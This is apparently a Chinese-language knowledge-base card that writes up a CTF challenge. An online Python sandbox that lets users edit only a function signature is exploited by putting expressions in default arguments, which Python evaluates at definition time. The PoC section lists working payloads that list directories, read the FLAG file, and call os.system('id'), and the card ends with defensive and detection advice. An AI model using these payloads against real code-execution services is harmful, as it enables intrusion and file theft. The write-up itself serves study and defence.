---
id: web-python-function-signature-default-arg-def-time-rce
title: 在线 Python 教学沙箱只让改函数签名：把表达式写进默认参数，def 定义期求值即执行任意代码
type: scenario
domain: web
path: web/python
technique: python-function-signature-default-arg-def-time-eval
tags:
- python
- rce
- default-argument
- function-definition
- sandbox-escape
- web
- playground
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:45:07+08:00'
  notes: 已对照原文与截图核对：解释器输出区显示 def fun(a,b,c=print('7' * 7)) 提交即打印 7777777 与 True；listdir 回显 [FLAG, templates, manage.py, learn_python.py, python_ctf_thing]；open('FLAG','r').read() 读出 flag（值未写入卡）。默认参数 def 时求值机制与截图一致。未实机复现。
url: /docs/web/python/web-python-function-signature-default-arg-def-time-rce/
draft: false
kb_aliases:
- 函数签名默认参数注入
- 默认参数 def 时求值
- Python playground 签名框 RCE
- 在线 Python 教学站代码执行
- 只改函数签名的代码执行
- 默认参数表达式 列目录 读 FLAG
---

## 一句话结论

在线 Python 教学站的「match signature to body」页面只让用户填 `def fun(a, b, c=...):` 的参数清单，函数体固定为 `c = a + b; return c`。把默认参数写成一个带副作用的表达式（如 `c=print(__import__('os').listdir())`），Python 在 `def` 语句执行、创建函数对象的瞬间就会求值默认参数——“解释器”回显区直接输出结果；换成 `c=print(open('FLAG','r').read())` 即读出 flag。

## 原理

- Python 的函数默认参数在 `def` 语句**执行时**求值一次并绑定到函数对象上，而不是每次调用时求值。所以 `def fun(a, b, c=print('7' * 7)):` 一提交（只定义、尚未调用）就立即打印 `7777777`。
- 目标站点把用户提交的“签名”原样拼进 `def fun(<输入>):` 再整体执行（随后 `c = a + b; return c; print(fun(10, 12) == 22)`）。用户以为输入栏只接受参数名，但默认值位置是任意表达式的槽位。
- 表达式可以 `__import__('os')`：`__import__('os').listdir()` 列出工作目录（FLAG、templates、manage.py、learn_python.py、python_ctf_thing 等）；`open('FLAG','r').read()` 读文件。
- 默认参数求值发生在“解释器”的输出区，`print(...)` 的副作用输出直接回显，无需盲注或外带。
- 同类的“定义期求值”槽位还有装饰器表达式与注解；默认参数最直接。

## 触发条件

- Web 服务把用户输入的 Python 函数签名/默认参数拼进待执行代码（在线教学、代码评测、规则/公式配置类 playground）。
- 只限制了函数体或函数名，对默认参数里的表达式未做 AST 校验/剥离。
- 进程能 import 标准库、能读工作目录文件。
- 求值结果能回显（或可外带）。

## 利用步骤

1. 打开站点三页功能（修复代码 / match signature to body / code return），选 “match signature to body”。
2. 默认签名形如 `def fun( a,b,c=print('7' * 7) ):`，提交后回显 `7777777` 和 `True`，确认默认参数在定义期求值。
3. 改成 `def fun( a,b,c=print(__import__('os').listdir()) ):` 提交 → 回显目录列表（FLAG、templates、manage.py、learn_python.py 等）。
4. 改成 `def fun( a,b,c=print(open('FLAG','r').read()) ):` → 回显 flag。

## PoC

```text
# 在“函数签名”输入框提交（服务器拼成 def fun(<这里>): 后执行）
def fun( a,b,c=print(__import__('os').listdir()) ):
def fun( a,b,c=print(open('FLAG','r').read()) ):
```

```python
# 同机制的通用最小载荷：默认参数在 def 时求值
def f(x=__import__('os').system('id')):
    pass
```

## 变体与关联

- [[ai-security-agent-security-langflow-cve-2025-3248-validate-code-default-arg-rce]]（Langflow CVE-2025-3248：`/api/v1/validate/code` 编译并 exec 顶层 FunctionDef，默认参数定义期执行——同一语言机制的产品化案例，本卡是 CTF 在线 Python 沙箱里的表单注入版）
- [[web-python-eval-exec-concat-expression-injection]]、[[web-python-eval-percent-c-char-blacklist-file-read]]、[[web-python-eval-type-param-quote-break-chunked-script-rce]]（eval 拼接/黑名单类 Python 代码执行）
- [[web-python-recursive-merge-function-kwdefaults-pollution]]（另一条围绕默认参数的利用：污染 `__kwdefaults__`）
- 边界：若服务端用 AST 只允许参数名为标识符、或把默认值剥离，则此法失效；默认值被禁时可试注解/装饰器槽位。

## 检测与防御

- 不要 exec 用户提交的代码或函数定义；如必须解析签名，用 `ast.parse` 且只取参数名，拒绝/忽略 default、decorator、annotation 表达式。
- 沙箱内限制 `__import__`/builtins 与文件系统访问。
- 检测：请求中出现 `def ` 且同时含 `__import__`、`open(`、`print(`、`eval(` 等即告警。
